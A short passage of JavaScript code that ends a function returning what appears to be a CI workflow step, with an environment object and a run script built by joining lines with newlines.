        env: stepEnv,
        run: scriptLines.join('\n'),
      },
    ],
  };
}
